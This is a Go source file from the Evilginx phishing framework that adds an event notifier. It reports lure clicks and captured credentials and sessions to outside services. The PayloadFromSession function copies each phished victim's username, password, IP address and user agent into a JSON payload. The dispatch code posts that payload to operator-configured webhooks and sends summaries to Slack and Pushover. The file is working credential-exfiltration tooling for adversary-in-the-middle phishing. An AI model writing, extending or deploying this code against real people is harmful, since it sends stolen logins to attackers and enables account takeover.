package core

import (
	"bytes"
	"encoding/json"
	"fmt"
	"net/http"
	"strings"
	"sync"
	"time"

	"github.com/kgretzky/evilginx2/log"
)

const (
	EventLureClicked         = "lure_clicked"
	EventLureLanded          = "lure_landed"
	EventCredentialCaptured  = "credential_captured"
	EventSessionCaptured     = "session_captured"
)

type EventSubscriptions struct {
	LureClicked        bool `mapstructure:"lure_clicked" json:"lure_clicked"`
	LureLanded         bool `mapstructure:"lure_landed" json:"lure_landed"`
	CredentialCaptured bool `mapstructure:"credential_captured" json:"credential_captured"`
	SessionCaptured    bool `mapstructure:"session_captured" json:"session_captured"`
}

type WebhookConfig struct {
	Name    string `mapstructure:"name" json:"name"`
	URL     string `mapstructure:"url" json:"url"`
	Enabled bool   `mapstructure:"enabled" json:"enabled"`
}

type PushoverConfig struct {
	Enabled  bool   `mapstructure:"enabled" json:"enabled"`
	UserKey  string `mapstructure:"user_key" json:"user_key"`
	APIToken string `mapstructure:"api_token" json:"api_token"`
}

type SlackConfig struct {
	Enabled    bool   `mapstructure:"enabled" json:"enabled"`
	WebhookURL string `mapstructure:"webhook_url" json:"webhook_url"`
}

type EventNotificationsConfig struct {
	Enabled  bool               `mapstructure:"enabled" json:"enabled"`
	Events   EventSubscriptions `mapstructure:"events" json:"events"`
	Webhooks []WebhookConfig    `mapstructure:"webhooks" json:"webhooks"`
	Pushover PushoverConfig     `mapstructure:"pushover" json:"pushover"`
	Slack    SlackConfig        `mapstructure:"slack" json:"slack"`
}

type EventPayload struct {
	Event      string                 `json:"event"`
	ServerName string                 `json:"server_name,omitempty"`
	Timestamp  string                 `json:"timestamp"`
	Phishlet   string                 `json:"phishlet,omitempty"`
	SessionID  int                    `json:"session_id,omitempty"`
	SessionSid string                 `json:"session_sid,omitempty"`
	RemoteIP   string                 `json:"remote_ip,omitempty"`
	UserAgent  string                 `json:"user_agent,omitempty"`
	Username   string                 `json:"username,omitempty"`
	Password   string                 `json:"password,omitempty"`
	LureID     string                 `json:"lure_id,omitempty"`
	LurePath   string                 `json:"lure_path,omitempty"`
	Creator    string                 `json:"creator,omitempty"`
	Custom     map[string]string      `json:"custom,omitempty"`
	Extra      map[string]interface{} `json:"extra,omitempty"`
}

type EventNotifier struct {
	cfg        *EventNotificationsConfig
	serverName string
	client     *http.Client
	wg         sync.WaitGroup
}

func NewEventNotifier() *EventNotifier {
	return &EventNotifier{
		client: &http.Client{Timeout: 12 * time.Second},
	}
}

func (n *EventNotifier) Configure(cfg *EventNotificationsConfig) {
	if cfg == nil {
		n.cfg = &EventNotificationsConfig{}
		return
	}
	n.cfg = cfg
}

func (n *EventNotifier) SetServerName(name string) {
	n.serverName = name
}

func (n *EventNotifier) IsEnabled() bool {
	return n.cfg != nil && n.cfg.Enabled
}

func (n *EventNotifier) subscribed(event string) bool {
	if n.cfg == nil || !n.cfg.Enabled {
		return false
	}
	switch event {
	case EventLureClicked:
		return n.cfg.Events.LureClicked
	case EventLureLanded:
		return n.cfg.Events.LureLanded
	case EventCredentialCaptured:
		return n.cfg.Events.CredentialCaptured
	case EventSessionCaptured:
		return n.cfg.Events.SessionCaptured
	default:
		return false
	}
}

func (n *EventNotifier) Emit(event string, payload EventPayload) {
	if !n.subscribed(event) {
		return
	}
	payload.Event = event
	if payload.ServerName == "" {
		payload.ServerName = n.serverName
	}
	if payload.Timestamp == "" {
		payload.Timestamp = time.Now().UTC().Format(time.RFC3339)
	}

	n.wg.Add(1)
	go func() {
		defer n.wg.Done()
		n.dispatch(payload)
	}()
}

func (n *EventNotifier) dispatch(payload EventPayload) {
	body, err := json.Marshal(payload)
	if err != nil {
		log.Error("events: failed to marshal payload: %v", err)
		return
	}

	for _, wh := range n.cfg.Webhooks {
		if wh.Enabled && wh.URL != "" {
			n.postJSON(wh.URL, body, "webhook:"+wh.Name)
		}
	}

	if n.cfg.Slack.Enabled && n.cfg.Slack.WebhookURL != "" {
		slackBody, _ := json.Marshal(map[string]string{
			"text": n.formatSlackText(payload),
		})
		n.postJSON(n.cfg.Slack.WebhookURL, slackBody, "slack")
	}

	if n.cfg.Pushover.Enabled && n.cfg.Pushover.UserKey != "" && n.cfg.Pushover.APIToken != "" {
		n.sendPushover(payload)
	}
}

func (n *EventNotifier) postJSON(url string, body []byte, label string) {
	req, err := http.NewRequest(http.MethodPost, url, bytes.NewReader(body))
	if err != nil {
		log.Error("events: %s request error: %v", label, err)
		return
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := n.client.Do(req)
	if err != nil {
		log.Error("events: %s delivery failed: %v", label, err)
		return
	}
	defer resp.Body.Close()
	if resp.StatusCode >= 300 {
		log.Warning("events: %s returned status %d", label, resp.StatusCode)
	}
}

func (n *EventNotifier) sendPushover(payload EventPayload) {
	form := fmt.Sprintf("token=%s&user=%s&title=%s&message=%s",
		payloadEscape(n.cfg.Pushover.APIToken),
		payloadEscape(n.cfg.Pushover.UserKey),
		payloadEscape("Evilginx: "+payload.Event),
		payloadEscape(n.formatPushoverMessage(payload)),
	)
	req, err := http.NewRequest(http.MethodPost, "https://api.pushover.net/1/messages.json", strings.NewReader(form))
	if err != nil {
		log.Error("events: pushover request error: %v", err)
		return
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := n.client.Do(req)
	if err != nil {
		log.Error("events: pushover delivery failed: %v", err)
		return
	}
	defer resp.Body.Close()
}

func (n *EventNotifier) formatSlackText(p EventPayload) string {
	var b strings.Builder
	fmt.Fprintf(&b, "*%s*\n", p.Event)
	if p.Phishlet != "" {
		fmt.Fprintf(&b, "phishlet: `%s`\n", p.Phishlet)
	}
	if p.SessionID > 0 {
		fmt.Fprintf(&b, "session: `%d`\n", p.SessionID)
	}
	if p.Username != "" {
		fmt.Fprintf(&b, "username: `%s`\n", p.Username)
	}
	if p.RemoteIP != "" {
		fmt.Fprintf(&b, "ip: `%s`\n", p.RemoteIP)
	}
	return b.String()
}

func (n *EventNotifier) formatPushoverMessage(p EventPayload) string {
	var b strings.Builder
	fmt.Fprintf(&b, "event: %s\n", p.Event)
	if p.Phishlet != "" {
		fmt.Fprintf(&b, "phishlet: %s\n", p.Phishlet)
	}
	if p.SessionID > 0 {
		fmt.Fprintf(&b, "session: %d\n", p.SessionID)
	}
	if p.Username != "" {
		fmt.Fprintf(&b, "username: %s\n", p.Username)
	}
	if p.RemoteIP != "" {
		fmt.Fprintf(&b, "ip: %s\n", p.RemoteIP)
	}
	return b.String()
}

func payloadEscape(s string) string {
	return strings.NewReplacer("&", "%26", "=", "%3D", "+", "%2B").Replace(s)
}

func (n *EventNotifier) Wait() {
	n.wg.Wait()
}

func (n *EventNotifier) PayloadFromSession(s *Session, sessionID int, event string) EventPayload {
	p := EventPayload{
		Phishlet:   s.Name,
		SessionID:  sessionID,
		SessionSid: s.Id,
		RemoteIP:   s.RemoteAddr,
		UserAgent:  s.UserAgent,
		Username:   s.Username,
		Password:   s.Password,
	}
	if s.PhishLure != nil {
		p.LurePath = s.PhishLure.Path
		p.Creator = s.PhishLure.Creator
	}
	if len(s.Custom) > 0 {
		p.Custom = make(map[string]string)
		for k, v := range s.Custom {
			p.Custom[k] = v
		}
	}
	return p
}
